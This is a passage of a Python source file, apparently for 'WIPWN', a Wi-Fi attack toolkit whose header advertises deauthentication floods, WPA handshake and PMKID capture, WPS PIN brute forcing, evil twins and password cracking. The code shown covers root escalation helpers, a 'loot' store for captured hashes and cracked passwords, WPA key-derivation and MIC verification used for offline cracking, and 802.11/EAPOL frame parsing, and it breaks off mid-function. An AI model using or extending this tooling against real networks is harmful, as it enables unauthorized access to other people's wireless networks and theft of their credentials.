#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
=====================================================================
  WIPWN  v4.0.0   ·   Wireless Pwn Toolkit
  Termux / Android (rooted) · Linux · macOS
---------------------------------------------------------------------
  Author   : Mohammad Alamin
  GitHub   : @anbuinfosec
  Telegram : @AnbuSoft

  What it does
    * monitor mode setup (iw / airmon-ng / iwconfig, multi-fallback)
    * network scan (airodump-ng csv + iw dev scan) -> loot database
    * WPA2 handshake capture + deauth (airodump-ng + aireplay-ng or raw)
    * PMKID capture (hcxdumptool / built-in pcap analyser)
    * WPS: wash scan, pixie-dust, PIN attack, PIN candidate generator
    * WPS lab (OneShot-Extended style): wpa_supplicant + pixiewps, no
      monitor mode - PIN / null PIN / PBC / pixie-dust / online brute
      force with resume, vendor PIN algorithms, iw WPS scanner, lock
      handling, session save, Android wifi / MediaTek wmtWifi handling,
      interfering-process kill + restore
    * WPA3-SAE: SAE capture, transition-mode detection, evil twin
    * offline cracker: dictionary / rules / mask / numeric, pure python
      with multiprocessing, reads .pcap .pcapng .22000 and the loot DB
    * auto connect with the recovered PSK (wpa_cli / wpa_supplicant /
      Android `cmd wifi connect-network`)
    * NEW in 4.0: deauth flood, hidden SSID reveal, smart wordlist
      generator, HTML reports, hashcat 22000 wrapper, OUI vendor lookup,
      client list, MAC spoof, wifi QR share, one-command installer and
      BEAST MODE full auto chain (pwn)
    * colored interactive menu, tables, progress, session log

  Quick start (Termux)
    pkg update && pkg install python
    python wipwn.py install --full        # pkg install everything
    tsu
    python wipwn.py                       # interactive menu
    python wipwn.py pwn --target <bssid>  # full auto chain
=====================================================================
"""
from __future__ import annotations

import argparse
import csv
import datetime as dt
import hashlib
import hmac
import itertools
import json
import os
import random
import re
import shlex
import shutil
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import traceback
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any, Dict, Iterable, Iterator, List, Optional, Sequence, Tuple

VERSION = "4.0.0"
PKG = "wipwn"
AUTHOR = "Mohammad Alamin"
GITHUB = "@anbuinfosec"
TELEGRAM = "@AnbuSoft"

HOME = Path(os.path.expanduser("~"))
BASE_DIR = Path(os.environ.get("WIPWN_HOME") or (HOME / ".wipwn"))
LOOT_DIR = BASE_DIR / "loot"
CAP_DIR = BASE_DIR / "caps"
LOG_DIR = BASE_DIR / "logs"
WL_DIR = BASE_DIR / "wordlists"
RUN_DIR = BASE_DIR / "run"


# =====================================================================
#  colors / terminal output
# =====================================================================

class A:
    RESET = "\033[0m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    UND = "\033[4m"
    REV = "\033[7m"
    BLACK = "\033[30m"
    RED = "\033[31m"
    GREEN = "\033[32m"
    YELLOW = "\033[33m"
    BLUE = "\033[34m"
    MAGENTA = "\033[35m"
    CYAN = "\033[36m"
    WHITE = "\033[37m"
    GRAY = "\033[38;5;244m"
    ORANGE = "\033[38;5;208m"
    BRED = "\033[38;5;196m"
    BGREEN = "\033[38;5;46m"
    BYELLOW = "\033[38;5;226m"
    BBLUE = "\033[38;5;39m"
    BMAGENTA = "\033[38;5;201m"
    BCYAN = "\033[38;5;51m"
    BWHITE = "\033[38;5;231m"
    BG_RED = "\033[41m"
    BG_GREEN = "\033[42m"
    BG_BLUE = "\033[44m"
    BG_DARK = "\033[48;5;236m"


COLOR = False


def init_colors(force: Optional[bool] = None) -> None:
    global COLOR
    if force is not None:
        COLOR = bool(force)
        return
    if os.environ.get("NO_COLOR"):
        COLOR = False
    elif os.environ.get("FORCE_COLOR"):
        COLOR = True
    else:
        try:
            COLOR = sys.stdout.isatty()
        except Exception:
            COLOR = False


ANSI_RE = re.compile(r"\x1b\[[0-9;]*[A-Za-z]")


def vlen(s: str) -> int:
    return len(ANSI_RE.sub("", s))


def paint(text: Any, *styles: str) -> str:
    text = str(text)
    if not COLOR or not styles:
        return text
    return "".join(styles) + text + A.RESET


def strip_color(s: str) -> str:
    return ANSI_RE.sub("", s)


def term_width(default: int = 80) -> int:
    try:
        return max(40, shutil.get_terminal_size((default, 24)).columns)
    except Exception:
        return default


def clear_screen() -> None:
    if COLOR:
        sys.stdout.write("\033[2J\033[H")
        sys.stdout.flush()


def ok(msg: Any) -> None:
    print(paint(" [+] ", A.BGREEN, A.BOLD) + str(msg))


def bad(msg: Any) -> None:
    print(paint(" [-] ", A.BRED, A.BOLD) + str(msg))


def warn(msg: Any) -> None:
    print(paint(" [!] ", A.BYELLOW, A.BOLD) + str(msg))


def info(msg: Any) -> None:
    print(paint(" [*] ", A.BCYAN, A.BOLD) + str(msg))


def step(msg: Any) -> None:
    print(paint(" >>> ", A.BMAGENTA, A.BOLD) + paint(str(msg), A.BOLD))


def hint(msg: Any) -> None:
    print(paint("     " + str(msg), A.GRAY))


def kv(k: str, v: Any, w: int = 16) -> None:
    print("  " + paint(k.ljust(w), A.GRAY) + str(v))


def die(msg: str, code: int = 1) -> None:
    bad(msg)
    sys.exit(code)


def box(title: str, lines: Sequence[str] = (), col: str = A.BCYAN,
        width: Optional[int] = None) -> None:
    """Draw a rounded box around lines (ANSI aware)."""
    body = [paint(title, A.BOLD, col)] if title else []
    body += list(lines)
    w = max([vlen(x) for x in body] + [20])
    if width:
        w = max(w, width)
    inner = w + 2
    print(paint("╭" + "─" * inner + "╮", col))
    for ln in body:
        pad = inner - 1 - vlen(ln)
        print(paint("│", col) + " " + ln + " " * max(0, pad) + paint("│", col))
    print(paint("╰" + "─" * inner + "╯", col))


BANNER_ROWS = [
    "WIPWN",
    "VERSION: %s" % VERSION,
    "AUTHOR: %s" % AUTHOR,
    "GITHUB: github.com/anbuinfosec",
    "TELEGRAM: %s" % TELEGRAM,
]


def banner(compact: bool = False) -> None:
    """Classic WIPWN boxed banner (yellow frame, green title)."""
    inner = max(vlen(r) for r in BANNER_ROWS) + 4
    print()
    print(paint("╔" + "═" * inner + "╗", A.BYELLOW, A.BOLD))
    for i, row in enumerate(BANNER_ROWS):
        pad = inner - vlen(row)
        left = pad // 2
        right = pad - left
        col = A.BGREEN if i == 0 else A.BWHITE
        print(paint("║", A.BYELLOW, A.BOLD) + " " * left + paint(row, col, A.BOLD)
              + " " * right + paint("║", A.BYELLOW, A.BOLD))
    print(paint("╚" + "═" * inner + "╝", A.BYELLOW, A.BOLD))
    print()


def table(headers: Sequence[str], rows: Sequence[Sequence[Any]],
          title: str = "", col: str = A.BCYAN) -> None:
    if title:
        print(); print(paint("  ── " + title + " " + "─" * max(0, 30 - len(title)), col))
    cols = len(headers)
    widths = [vlen(str(h)) for h in headers]
    for r in rows:
        for i in range(cols):
            cell = r[i] if i < len(r) else ""
            widths[i] = max(widths[i], vlen(str(cell)))
    line = "  " + "  ".join(paint(str(headers[i]).ljust(widths[i]), A.BOLD, A.UND)
                            for i in range(cols))
    print(line)
    print("  " + "  ".join(paint("─" * widths[i], A.GRAY) for i in range(cols)))
    for r in rows:
        out = []
        for i in range(cols):
            cell = r[i] if i < len(r) else ""
            pad = widths[i] - vlen(str(cell))
            out.append(str(cell) + " " * max(0, pad))
        print("  " + "  ".join(out))


def now_str() -> str:
    return dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def ts_file() -> str:
    return dt.datetime.now().strftime("%Y%m%d-%H%M%S")


def dur_str(sec: float) -> str:
    sec = int(max(0, sec))
    if sec < 60:
        return "%ds" % sec
    if sec < 3600:
        return "%dm%02ds" % (sec // 60, sec % 60)
    return "%dh%02dm" % (sec // 3600, (sec % 3600) // 60)


def safe_name(s: str, maxlen: int = 40) -> str:
    s = re.sub(r"[^A-Za-z0-9._-]+", "_", (s or "x").strip())
    return s[:maxlen] or "x"


def log(msg: str, tag: str = "INFO") -> None:
    try:
        ensure_dirs()
        with open(LOG_DIR / "wipwn.log", "a", encoding="utf-8") as f:
            f.write("%s [%s] %s\n" % (now_str(), tag, msg))
    except Exception:
        pass


def ensure_dirs() -> None:
    for d in (BASE_DIR, LOOT_DIR, CAP_DIR, LOG_DIR, WL_DIR, RUN_DIR,
              BASE_DIR / "sessions", BASE_DIR / "pixiewps", BASE_DIR / "reports"):
        try:
            d.mkdir(parents=True, exist_ok=True)
        except Exception:
            pass


# =====================================================================
#  shell helpers (root aware)
# =====================================================================

class ShError(RuntimeError):
    def __init__(self, cmd: Any, rc: int, out: str = "", err: str = ""):
        self.cmd, self.rc, self.out, self.err = cmd, rc, out, err
        super().__init__("rc=%s cmd=%s err=%s" % (rc, cmd, (err or "")[:200]))


_SU_BIN: Optional[str] = None
_SU_OK: Optional[bool] = None
_EUID = os.geteuid() if hasattr(os, "geteuid") else 0


def su_bin() -> Optional[str]:
    global _SU_BIN
    if _SU_BIN is None:
        _SU_BIN = shutil.which("su") or ""
    return _SU_BIN or None


def is_root() -> bool:
    return _EUID == 0


def su_works() -> bool:
    global _SU_OK
    if _SU_OK is not None:
        return _SU_OK
    if is_root():
        _SU_OK = True
        return True
    if not su_bin():
        _SU_OK = False
        return False
    try:
        p = subprocess.run([su_bin(), "-c", "id -u"], capture_output=True,
                           text=True, timeout=10)
        _SU_OK = p.returncode == 0 and p.stdout.strip() == "0"
    except Exception:
        _SU_OK = False
    return _SU_OK


def have_root() -> bool:
    return is_root() or su_works()


def rootify(args: Sequence[str]) -> List[str]:
    """Wrap argv so it runs as root (directly or through su -c)."""
    args = [str(a) for a in args]
    if is_root():
        return args
    if su_works():
        return [su_bin(), "-c", " ".join(shlex.quote(a) for a in args)]
    raise ShError(args, 1, "", "no root (run `tsu`, or Magisk su)")


def require_root() -> None:
    if not have_root():
        bad("root is required for this action")
        hint("Termux: pkg install tsu  then run:  tsu  ->  python wipwn.py")
        hint("Magisk: grant root to Termux, then `su -c 'python wipwn.py'`")
        sys.exit(2)


def run(args: Any, timeout: Optional[float] = None, check: bool = False,
        root: bool = False, capture: bool = True, text: bool = True,
        cwd: Optional[str] = None) -> subprocess.CompletedProcess:
    if isinstance(args, str):
        args = shlex.split(args)
    cmd = rootify(args) if root else [str(a) for a in args]
    log("exec: " + " ".join(str(a) for a in args), "CMD")
    try:
        p = subprocess.run(cmd, capture_output=capture, text=text,
                           timeout=timeout, cwd=cwd)
    except FileNotFoundError as e:
        p = subprocess.CompletedProcess(cmd, 127, "" if text else b"", str(e))
    except subprocess.TimeoutExpired as e:
        p = subprocess.CompletedProcess(cmd, 124,
                                        (e.stdout or ("" if text else b"")),
                                        (e.stderr or ("" if text else b"")))
    except Exception as e:
        p = subprocess.CompletedProcess(cmd, 1, "" if text else b"", str(e))
    if check and p.returncode != 0:
        raise ShError(" ".join(cmd), p.returncode, p.stdout, p.stderr)
    return p


def run_out(args: Any, timeout: Optional[float] = None, root: bool = False) -> str:
    p = run(args, timeout=timeout, root=root)
    out = p.stdout or ""
    if not isinstance(out, str):
        out = out.decode("utf-8", "replace")
    return out


def run_rc(args: Any, timeout: Optional[float] = None, root: bool = False) -> Tuple[int, str]:
    p = run(args, timeout=timeout, root=root)
    out = (p.stdout or "") + (p.stderr or "")
    if not isinstance(out, str):
        out = out.decode("utf-8", "replace")
    return p.returncode, out


def which(tool: str) -> Optional[str]:
    return shutil.which(tool)


def has(tool: str) -> bool:
    return bool(which(tool))


def need_tools(names: Sequence[str]) -> List[str]:
    missing = [n for n in names if not which(n)]
    if missing:
        warn("missing tools: " + ", ".join(missing))
    return missing


def popen_bg(args: Any, root: bool = False, logfile: Optional[Path] = None,
             stdout_pipe: bool = False) -> subprocess.Popen:
    if isinstance(args, str):
        args = shlex.split(args)
    cmd = rootify(args) if root else [str(a) for a in args]
    log("bg: " + " ".join(str(a) for a in args), "CMD")
    out = subprocess.PIPE if stdout_pipe else subprocess.DEVNULL
    err = subprocess.DEVNULL
    lf = None
    if logfile is not None:
        try:
            logfile.parent.mkdir(parents=True, exist_ok=True)
            lf = open(logfile, "ab")
            out = lf
            err = subprocess.STDOUT
        except Exception:
            pass
    p = subprocess.Popen(cmd, stdout=out, stderr=err, stdin=subprocess.DEVNULL,
                         start_new_session=True)
    p._wf_logfile = lf  # type: ignore[attr-defined]
    return p


def stop_proc(p: Optional[subprocess.Popen], wait: float = 3.0) -> None:
    if p is None:
        return
    try:
        if p.poll() is None:
            try:
                os.killpg(os.getpgid(p.pid), signal.SIGTERM)
            except Exception:
                p.terminate()
            try:
                p.wait(timeout=wait)
            except Exception:
                try:
                    os.killpg(os.getpgid(p.pid), signal.SIGKILL)
                except Exception:
                    p.kill()
        lf = getattr(p, "_wf_logfile", None)
        if lf:
            try:
                lf.close()
            except Exception:
                pass
    except Exception:
        pass


class Spinner:
    """Tiny spinner for short blocking actions."""

    FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]

    def __init__(self, text: str = "working", enabled: Optional[bool] = None):
        self.text = text
        self.enabled = COLOR if enabled is None else enabled
        self._stop = threading.Event()
        self._t: Optional[threading.Thread] = None

    def __enter__(self) -> "Spinner":
        if self.enabled:
            self._t = threading.Thread(target=self._spin, daemon=True)
            self._t.start()
        return self

    def _spin(self) -> None:
        i = 0
        while not self._stop.is_set():
            fr = self.FRAMES[i % len(self.FRAMES)]
            sys.stdout.write("\r" + paint(fr + " " + self.text, A.BCYAN))
            sys.stdout.flush()
            i += 1
            time.sleep(0.08)

    def __exit__(self, *exc: Any) -> None:
        self._stop.set()
        if self._t:
            self._t.join(timeout=1)
            sys.stdout.write("\r" + " " * (vlen(self.text) + 4) + "\r")
            sys.stdout.flush()


# =====================================================================
#  loot database
# =====================================================================

def ensure_dirs_placeholder() -> None:  # kept for clarity
    ensure_dirs()


class Loot:
    """Persistent JSON store: networks, hashes, cracked creds, wps info."""

    FIELDS_BYTES = ("mic", "ap", "sta", "essid", "nonce", "eapol", "pmkid")

    def __init__(self, path: Optional[Path] = None):
        ensure_dirs()
        self.path = Path(path) if path else (LOOT_DIR / "loot.json")
        self.data: Dict[str, Any] = {
            "version": VERSION,
            "networks": {},
            "hashes": [],
            "cracked": [],
            "wps": {},
            "notes": [],
            "updated": None,
        }
        self.load()

    # ---- io -----------------------------------------------------------
    def load(self) -> None:
        if self.path.exists():
            try:
                d = json.loads(self.path.read_text(encoding="utf-8"))
                if isinstance(d, dict):
                    self.data.update(d)
                for k in ("networks", "hashes", "cracked", "wps"):
                    if not isinstance(self.data.get(k), (dict, list)):
                        self.data[k] = {} if k in ("networks", "wps") else []
            except Exception as e:
                warn("loot file unreadable (%s), starting fresh" % e)

    def save(self) -> None:
        self.data["updated"] = now_str()
        try:
            tmp = self.path.with_suffix(".tmp")
            tmp.write_text(json.dumps(self.data, indent=1, ensure_ascii=False),
                           encoding="utf-8")
            tmp.replace(self.path)
        except Exception as e:
            warn("could not save loot: %s" % e)

    # ---- networks -----------------------------------------------------
    def add_network(self, rec: Dict[str, Any]) -> None:
        bssid = (rec.get("bssid") or "").lower()
        if not bssid:
            return
        cur = self.data["networks"].get(bssid, {})
        for k, v in rec.items():
            if v is not None and v != "":
                cur[k] = v
        cur["bssid"] = bssid
        cur["seen"] = now_str()
        self.data["networks"][bssid] = cur

    def net(self, bssid: str) -> Optional[Dict[str, Any]]:
        return self.data["networks"].get((bssid or "").lower())

    def nets(self) -> List[Dict[str, Any]]:
        items = list(self.data["networks"].values())
        items.sort(key=lambda n: (n.get("rssi") if isinstance(n.get("rssi"), int) else -999),
                   reverse=True)
        return items

    def find_ssid(self, ssid: str) -> List[Dict[str, Any]]:
        s = (ssid or "").lower()
        return [n for n in self.data["networks"].values()
                if (n.get("ssid") or "").lower() == s]

    # ---- hashes -------------------------------------------------------
    @classmethod
    def rec_to_json(cls, rec: Dict[str, Any]) -> Dict[str, Any]:
        out = {}
        for k, v in rec.items():
            if isinstance(v, (bytes, bytearray)):
                out[k] = bytes(v).hex()
            elif isinstance(v, Path):
                out[k] = str(v)
            else:
                out[k] = v
        return out

    @classmethod
    def rec_from_json(cls, rec: Dict[str, Any]) -> Dict[str, Any]:
        out = dict(rec)
        for k in cls.FIELDS_BYTES:
            v = out.get(k)
            if isinstance(v, str):
                try:
                    out[k] = bytes.fromhex(v)
                except Exception:
                    pass
        return out

    def add_hash(self, rec: Dict[str, Any]) -> bool:
        j = self.rec_to_json(rec)
        key = (j.get("type"), j.get("pmkid") if j.get("type") == "01" else j.get("mic"),
               j.get("ap"), j.get("sta"))
        for h in self.data["hashes"]:
            k2 = (h.get("type"), h.get("pmkid") if h.get("type") == "01" else h.get("mic"),
                  h.get("ap"), h.get("sta"))
            if k2 == key:
                return False
        j["added"] = now_str()
        self.data["hashes"].append(j)
        return True

    def hashes(self) -> List[Dict[str, Any]]:
        return [self.rec_from_json(h) for h in self.data["hashes"]]

    def add_cracked(self, ssid: str, psk: str, bssid: str = "",
                    source: str = "") -> bool:
        for c in self.data["cracked"]:
            if c.get("ssid") == ssid and c.get("psk") == psk:
                return False
        self.data["cracked"].append({
            "ssid": ssid, "psk": psk, "bssid": (bssid or "").lower(),
            "source": source, "time": now_str(),
        })
        return True

    def cracked(self) -> List[Dict[str, Any]]:
        return list(self.data["cracked"])

    def cracked_psk(self, ssid: str) -> Optional[str]:
        for c in self.data["cracked"]:
            if c.get("ssid") == ssid:
                return c.get("psk")
        return None

    def add_wps(self, bssid: str, info: Dict[str, Any]) -> None:
        cur = self.data["wps"].get(bssid.lower(), {})
        cur.update(info)
        self.data["wps"][bssid.lower()] = cur


# =====================================================================
#  mac / hex helpers
# =====================================================================

MAC_RE = re.compile(r"^([0-9a-fA-F]{2}[:\-]?){5}[0-9a-fA-F]{2}$")


def mac_b(s: Any) -> bytes:
    """'aa:bb:cc:dd:ee:ff' | 'aabbccddeeff' -> 6 bytes."""
    if isinstance(s, (bytes, bytearray)):
        if len(s) == 6:
            return bytes(s)
        s = bytes(s).decode("ascii", "replace")
    h = re.sub(r"[^0-9a-fA-F]", "", str(s))
    if len(h) != 12:
        raise ValueError("not a mac: %r" % (s,))
    return bytes.fromhex(h)


def mac_s(b: Any) -> str:
    if isinstance(b, str):
        try:
            b = mac_b(b)
        except Exception:
            return b
    return ":".join("%02x" % x for x in bytes(b))


def mac_hex(b: Any) -> str:
    if isinstance(b, str):
        try:
            b = mac_b(b)
        except Exception:
            return re.sub(r"[^0-9a-fA-F]", "", b).lower()
    return bytes(b).hex()


def is_hex(s: str) -> bool:
    return bool(s) and len(s) % 2 == 0 and all(c in "0123456789abcdefABCDEF" for c in s)


# =====================================================================
#  crypto: PMK / PMKID / PTK / MIC  (pure python, no deps)
# =====================================================================

def pmk_from_psk(psk: str, ssid: bytes) -> bytes:
    """PMK = PBKDF2-HMAC-SHA1(passphrase, ssid, 4096, 32)."""
    return hashlib.pbkdf2_hmac("sha1", psk.encode("utf-8", "replace"), bytes(ssid), 4096, 32)


def calc_pmkid(pmk: bytes, ap_mac: bytes, sta_mac: bytes) -> bytes:
    """PMKID = HMAC-SHA1-128(PMK, "PMK Name" || AP || STA)."""
    return hmac.new(pmk, b"PMK Name" + bytes(ap_mac) + bytes(sta_mac), hashlib.sha1).digest()[:16]


def _prf(key: bytes, label: bytes, data: bytes, bits: int, hashfn) -> bytes:
    out = b""
    i = 0
    need = (bits + 7) // 8
    while len(out) < need:
        out += hmac.new(key, label + b"\x00" + data + bytes([i]), hashfn).digest()
        i += 1
    return out[:need]


def prf_hash_for(keyver: int):
    # key descriptor version: 1 -> HMAC-MD5 MIC, 2 -> HMAC-SHA1 MIC,
    # 3 -> HMAC-SHA256 (SHA-256 AKM, 802.11w / WPA2-SHA256)
    return hashlib.sha256 if keyver >= 3 else hashlib.sha1


def mic_hash_for(keyver: int):
    if keyver == 1:
        return hashlib.md5
    if keyver == 2:
        return hashlib.sha1
    return hashlib.sha256


def derive_ptk(pmk: bytes, ap_mac: bytes, sta_mac: bytes,
               anonce: bytes, snonce: bytes, keyver: int = 2,
               ptk_bits: int = 384) -> bytes:
    a, s = bytes(ap_mac), bytes(sta_mac)
    if s < a:
        a, s = s, a
    n1, n2 = bytes(anonce), bytes(snonce)
    if n2 < n1:
        n1, n2 = n2, n1
    data = a + s + n1 + n2
    return _prf(pmk, b"Pairwise key expansion", data, ptk_bits,
                prf_hash_for(keyver))


EAPOL_MIC_OFF = 81


def eapol_mic(eapol: bytes, kck: bytes, keyver: int) -> bytes:
    hf = mic_hash_for(keyver)
    zeroed = bytes(eapol[:EAPOL_MIC_OFF]) + b"\x00" * 16 + bytes(eapol[EAPOL_MIC_OFF + 16:])
    return hmac.new(kck[:len(kck)], zeroed, hf).digest()[:16]


def verify_pmkid(pmk: bytes, ap: bytes, sta: bytes, pmkid: bytes) -> bool:
    return hmac.compare_digest(calc_pmkid(pmk, ap, sta), bytes(pmkid))


def verify_eapol_mic(pmk: bytes, ap: bytes, sta: bytes, nonce_ap: bytes,
                     eapol: bytes, keyver: int, mic_expected: bytes) -> bool:
    if len(eapol) < EAPOL_MIC_OFF + 16:
        return False
    snonce = bytes(eapol[17:49])
    ptk = derive_ptk(pmk, ap, sta, nonce_ap, snonce, keyver)
    kck = ptk[:16]
    got = eapol_mic(eapol, kck, keyver)
    return hmac.compare_digest(got, bytes(mic_expected))


# =====================================================================
#  hashcat 22000 format
# =====================================================================

def rec_essid_bytes(rec: Dict[str, Any]) -> bytes:
    e = rec.get("essid")
    if isinstance(e, (bytes, bytearray)):
        return bytes(e)
    if isinstance(e, str):
        if is_hex(e) and len(e) % 2 == 0 and all(c in "0123456789abcdef" for c in e.lower()):
            try:
                return bytes.fromhex(e)
            except Exception:
                pass
        return e.encode("utf-8", "replace")
    return b""


def build_22000(rec: Dict[str, Any]) -> str:
    """Emit a hashcat mode 22000 line from a hash record."""
    essid_hex = rec_essid_bytes(rec).hex()
    if rec.get("type") == "01":
        pmkid = rec["pmkid"] if isinstance(rec["pmkid"], (bytes, bytearray)) else bytes.fromhex(str(rec["pmkid"]))
        return "WPA*01*%s*%s*%s*%s***" % (
            pmkid.hex(), mac_hex(rec["ap"]), mac_hex(rec["sta"]), essid_hex)
    mic = rec["mic"] if isinstance(rec["mic"], (bytes, bytearray)) else bytes.fromhex(str(rec["mic"]))
    nonce = rec["nonce"] if isinstance(rec["nonce"], (bytes, bytearray)) else bytes.fromhex(str(rec["nonce"]))
    eapol = rec["eapol"] if isinstance(rec["eapol"], (bytes, bytearray)) else bytes.fromhex(str(rec["eapol"]))
    mp = int(rec.get("msgpair", 0)) & 0xFF
    return "WPA*02*%s*%s*%s*%s*%s*%s*%02x" % (
        mic.hex(), mac_hex(rec["ap"]), mac_hex(rec["sta"]), essid_hex,
        nonce.hex(), eapol.hex(), mp)


def parse_22000(line: str) -> Optional[Dict[str, Any]]:
    """Parse a hashcat mode 22000 line into a record dict."""
    line = (line or "").strip()
    if not line or line.startswith("#"):
        return None
    p = line.split("*")
    if len(p) < 6 or p[0] != "WPA":
        return None
    typ = p[1]
    try:
        if typ == "01" and len(p) >= 6:
            return {
                "type": "01",
                "pmkid": bytes.fromhex(p[2]),
                "ap": bytes.fromhex(p[3]),
                "sta": bytes.fromhex(p[4]),
                "essid": bytes.fromhex(p[5]) if is_hex(p[5]) else p[5].encode(),
                "raw": line,
            }
        if typ == "02" and len(p) >= 9:
            eapol = bytes.fromhex(p[7])
            keyver = (struct.unpack(">H", eapol[5:7])[0] & 0x07) if len(eapol) > 6 else 2
            return {
                "type": "02",
                "mic": bytes.fromhex(p[2]),
                "ap": bytes.fromhex(p[3]),
                "sta": bytes.fromhex(p[4]),
                "essid": bytes.fromhex(p[5]) if is_hex(p[5]) else p[5].encode(),
                "nonce": bytes.fromhex(p[6]),
                "eapol": eapol,
                "keyver": keyver,
                "msgpair": int(p[8][:2], 16) if p[8] else 0,
                "raw": line,
            }
    except Exception:
        return None
    return None


def load_hash_file(path: Path) -> List[Dict[str, Any]]:
    """Load hashes from .22000/.txt lines, .pcap/.pcapng, or a loot json."""
    path = Path(path)
    suffix = path.suffix.lower()
    out: List[Dict[str, Any]] = []
    if suffix in (".pcap", ".pcapng", ".cap"):
        return analyze_capture(path)
    if suffix == ".json":
        try:
            d = json.loads(path.read_text(encoding="utf-8", errors="replace"))
            if isinstance(d, dict) and "hashes" in d:
                for h in d["hashes"]:
                    out.append(Loot.rec_from_json(h))
                return out
        except Exception:
            pass
    txt = path.read_text(encoding="utf-8", errors="replace")
    for line in txt.splitlines():
        rec = parse_22000(line)
        if rec:
            out.append(rec)
    return out


# =====================================================================
#  802.11 frame parsing
# =====================================================================

KEY_INFO_INSTALL = 0x0040
KEY_INFO_ACK = 0x0080
KEY_INFO_MIC = 0x0100
KEY_INFO_SECURE = 0x0200

LLC_SNAP_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"


def parse_ies(buf: bytes) -> Dict[int, List[bytes]]:
    ies: Dict[int, List[bytes]] = {}
    i = 0
    n = len(buf)
    while i + 2 <= n:
        t = buf[i]
        l = buf[i + 1]
        i += 2
        if i + l > n:
            break
        ies.setdefault(t, []).append(buf[i:i + l])
        i += l
    return ies


def parse_rsn(b: bytes) -> Dict[str, Any]:
    out: Dict[str, Any] = {"akms": [], "pairwise": [], "pmkids": [], "group": None,
                           "ver": 0}
    if len(b) < 2:
        return out
    try:
        out["ver"] = struct.unpack("<H", b[:2])[0]
        i = 2
        if len(b) < i + 4:
            return out
        out["group"] = b[i:i + 4]
        i += 4
        if len(b) < i + 2:
            return out
        pc = struct.unpack("<H", b[i:i + 2])[0]
        i += 2
        for _ in range(pc):
            if len(b) < i + 4:
                break
            out["pairwise"].append(b[i:i + 4])
            i += 4
        if len(b) < i + 2:
            return out
        ac = struct.unpack("<H", b[i:i + 2])[0]
        i += 2
        for _ in range(ac):
            if len(b) < i + 4:
                break
            out["akms"].append(b[i + 3])
            i += 4
        i += 2  # RSN capabilities
        if len(b) >= i + 2:
            pmc = struct.unpack("<H", b[i:i + 2])[0]
            i += 2
            for _ in range(pmc):
                if len(b) < i + 16:
                    break
                out["pmkids"].append(b[i:i + 16])
                i += 16
    except Exception:
        pass
    return out


def parse_wps_ie(v: bytes) -> Dict[str, Any]:
    """Minimal WPS (WSC) IE parse: version + state + locked flag."""
    d: Dict[str, Any] = {"wps": True, "locked": False}
    try:
        body = v[4:]
        i = 0
        while i + 4 <= len(body):
            t, l = struct.unpack(">HH", body[i:i + 4])
            i += 4
            val = body[i:i + l]
            i += l
            if t == 0x1044 and len(val) >= 1:
                state = val[0]
                d["state"] = state
                if state & 0x80:
                    d["locked"] = True
            if t == 0x1054 and len(val) >= 8:
                d["model"] = val.decode("utf-8", "replace")
            if t == 0x1023 and len(val) >= 1:
                d["version"] = "%d.%d" % (val[0] >> 4, val[0] & 0xF)
            if t == 0x1047 and len(val) >= 6:
                d["uuid"] = val.hex()
    except Exception:
        pass
    return d


def parse_80211(frame: bytes) -> Optional[Dict[str, Any]]:
    """Decode the 802.11 header of a (radiotap-stripped) frame."""
    if len(frame) < 24:
        return None
    fc0, fc1 = frame[0], frame[1]
    ftype = (fc0 >> 2) & 0x3
    subtype = (fc0 >> 4) & 0xF
    tods = bool(fc1 & 0x01)
    fromds = bool(fc1 & 0x02)
    hlen = 24
    if ftype == 1:  # control
        return {"ftype": 1, "subtype": subtype, "toDS": tods, "fromDS": fromds,
                "addr1": frame[4:10], "addr2": frame[10:16], "addr3": frame[16:22],
                "bssid": frame[16:22], "sta": frame[10:16], "body": b""}
    if ftype == 2 and (subtype & 0x8):  # QoS data
        hlen += 2
        if fc1 & 0x80:  # HT control present
            hlen += 4
    if tods and fromds:
        hlen += 6  # addr4
    if hlen > len(frame):
        return None
    a1 = frame[4:10]
    a2 = frame[10:16]
    a3 = frame[16:22]
    if tods and not fromds:
        bssid, sta = a1, a2
    elif fromds and not tods:
        bssid, sta = a2, a1
    elif not tods and not fromds:
        bssid, sta = a3, a2
    else:
        bssid, sta = a2, a1
    return {"ftype": ftype, "subtype": subtype, "toDS": tods, "fromDS": fromds,
            "addr1": a1, "addr2": a2, "addr3": a3, "bssid": bssid, "sta": sta,
            "body": frame[hlen:]}


def find_eapol(frame: bytes) -> Optional[Dict[str, Any]]:
    """Return the EAPOL-Key structure inside a data frame, or None."""
    if len(frame) < 34:
        return None
    fc0, fc1 = frame[0], frame[1]
    if ((fc0 >> 2) & 0x3) != 2:
        return None
    subtype = (fc0 >> 4) & 0xF
    hlen = 24
    if subtype & 0x8:
        hlen += 2
        if fc1 & 0x80:
            hlen += 4
    if (fc1 & 0x03) == 0x03:
        hlen += 6
    if len(frame) < hlen + 8 + 99:
        return None
    if frame[hlen:hlen + 8] != LLC_SNAP_EAPOL:
        return None
    eapol = frame[hlen + 8:]
    if eapol[1] != 3:  # EAPOL-Key
        return None
    key_info = struct.unpack(">H", eapol[5:7])[0]
    key_ver = key_info & 0x07
    nonce = eapol[17:49]
    mic = eapol[81:97]
    key_data_len = struct.unpack(">H", eapol[97:99])[0]
    key_data = eapol[99:99 + key_data_len] if len(eapol) >= 99 else b""
    return {
        "eapol": eapol, "key_info": key_info, "key_ver": key_ver,
        "nonce": nonce, "mic": mic, "replay": eapol[9:17],
        "key_data": key_data, "mic_off": 81,
        "ack": bool(key_info & KEY_INFO_ACK),
        "has_mic": bool(key_info & KEY_INFO_MIC),
        "install": bool(key_info & KEY_INFO_INSTALL),
        "secure": bool(key_info & KEY_INFO_SECURE),
    }


def extract_pmkid_from_keydata(kd: bytes) -> Optional[bytes]:
    """PMKID KDE inside M1 key data: DD 14 00-0F-AC 04 <16 bytes>."""
    i = 0
    while i + 2 <= len(kd):
        t = kd[i]
        l = kd[i + 1]
        val = kd[i + 2:i + 2 + l]
        i += 2 + l
        if t == 0xDD and len(val) >= 20 and val[:4] == b"\x00\x0f\xac\x04":
            return val[4:20]
        if t == 0x30:  # RSN IE inside key data (group message)
            rsn = parse_rsn(val)
